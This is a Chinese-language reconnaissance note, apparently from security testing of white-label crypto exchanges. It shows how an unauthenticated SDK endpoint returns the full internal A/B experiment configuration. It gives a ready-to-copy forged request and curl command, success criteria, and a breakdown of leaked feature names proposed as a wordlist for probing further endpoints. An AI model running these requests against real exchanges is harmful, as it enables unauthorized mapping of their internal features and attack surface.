# 白标交易所 /priapi/dt/service/2/abtest_config/ 零凭据全量下发 AB 实验配置

## 适用条件
- 目标为 OKX 系白标/镜像交易所：SSR 前端 + `/priapi` 网关，其中 `/priapi/dt/...` 是 DT/AppLog 系 SDK 上报通道（响应头 `X-Tt-Logid`、下发 `tester_<aid>=...` Cookie）。
- **零账号 / 零 Cookie / 零 Token**：该端点只校验 SDK header 结构，不校验会话身份。
- 必须 `curl --noproxy '*'` 直连（平台 mitm 代理对该类域常 TLS 握手失败 = 假阴性）。
- 响应 `Content-Encoding: br`，必须 `--compressed` 或自行 brotli 解压；本实例 18938B 密文 → 79236B 明文。

## 主请求（可直接照抄，UUID 自造）
```http
POST /priapi/dt/service/2/abtest_config/ HTTP/1.1
Host: <白标域>
Content-Type: application/json; charset=UTF-8
Origin: https://<白标域>
Referer: https://<白标域>/en-eu/account/login
Accept-Encoding: br, gzip

{"header":{"aid":10000010,"user_unique_id":"<自造UUID>","anonymous_id":"<自造UUID>","app_id":10000010,"app_version":"0.12.907","os_name":"Linux","platform":"web","sdk_version":"5.2.13_tob","sdk_lib":"js","timezone":0,"tz_offset":0,"resolution":"1280x720","language":"en-US","custom":{"session_id":"<自造>"},"ab_url":"https://<白标域>/en-eu/account/login"}}
```

```bash
H='https://<白标域>'; U=$(cat /proc/sys/kernel/random/uuid); U2=$(cat /proc/sys/kernel/random/uuid)
curl -sS --noproxy '*' --compressed -D - "$H/priapi/dt/service/2/abtest_config/" \
  -H 'Content-Type: application/json; charset=UTF-8' \
  -H "Origin: $H" -H "Referer: $H/en-eu/account/login" \
  --data-binary "{\"header\":{\"aid\":10000010,\"user_unique_id\":\"$U\",\"anonymous_id\":\"$U2\",\"app_id\":10000010,\"app_version\":\"0.12.907\",\"os_name\":\"Linux\",\"platform\":\"web\",\"sdk_version\":\"5.2.13_tob\",\"sdk_lib\":\"js\",\"timezone\":0,\"tz_offset\":0,\"resolution\":\"1280x720\",\"language\":\"en-US\",\"custom\":{\"session_id\":\"$U\"},\"ab_url\":\"$H/en-eu/account/login\"}}" \
  | head -c 400
```

## 判据（四条同时成立才算数）
1. HTTP **200**（响应头含 `X-Tt-Logid`，可能下发 `Set-Cookie: tester_10000010=...`）；
2. 解压后顶层为 `{"message":"success","data":{...}}`；
3. `data` 为 **800+ 项字典**，每项字段集严格为 `{val,vid}`，例如：
   `"WA/TG_AB_TEST":{"val":"treatment","vid":"841"}`、`"WA/TG_AB_TEST_SIGNUP":{"val":"treatment","vid":"843"}`
   —— 只有这两个字段，没有 token/secret/URL/内网地址；
4. 换一个**全新匿名 UUID** 再发仍返回同规模（本实例 5 次独立会话 resp_len 18917~19045 密文，明文约 79KB），证明与会话无关、非单次偶发。

## 泄露面怎么读
838 条实验名就是内部功能开关/灰度策略的命名表，按关键词可反推未发布功能与风控框架：
`kyc 18 / withdraw 12 / risk 14 / fee 27 / deposit 7 / mfa 4 / oauth 1 / 2fa 1 / session 2 / admin 1`

样例（可直接作为后续端点猜测的字典）：
`core_mfa_passkey`、`core_oauth_list`、`core_reset_2fa`、`kyc_cache_user_risk_status`、
`cex_core_withdraw_history_detail_migration`、`bsc_wallet_sessionkey_create`、
`im_ok_core_sca_admin_selection_list`

## 边界（不要夸大）
- 仅内部标识与功能面泄露：无 http(s) URL、无 token/secret/password 字段、无 10.x/192.168 内网地址、无邮箱。
- 不构成凭据泄露，也不能直接绕过鉴权；价值在功能面测绘、未发布功能推断，以及实验名常与后端开关同名 → 可作后续接口/参数枚举字典。

## 失败原因速查
| 现象 | 原因 |
|---|---|
| 400 / 参数错误 | body 不是 `{"header":{...}}` 结构，或缺 `aid` / `app_id` |
| 404 或返回 SPA HTML | 打到主站前端而该路径未反代 `/priapi`；换 www/api 前缀域 |
| 000 / TLS EOF | 走了本地或平台代理，加 `--noproxy '*'` |
| 乱码 / 无法 json 解析 | 没解 brotli：`curl --compressed` 或 python `brotli.decompress` |
| 200 但 data 只有几条 | 命中了缓存/降级分支；换 UUID + 加时间戳 query 重试 |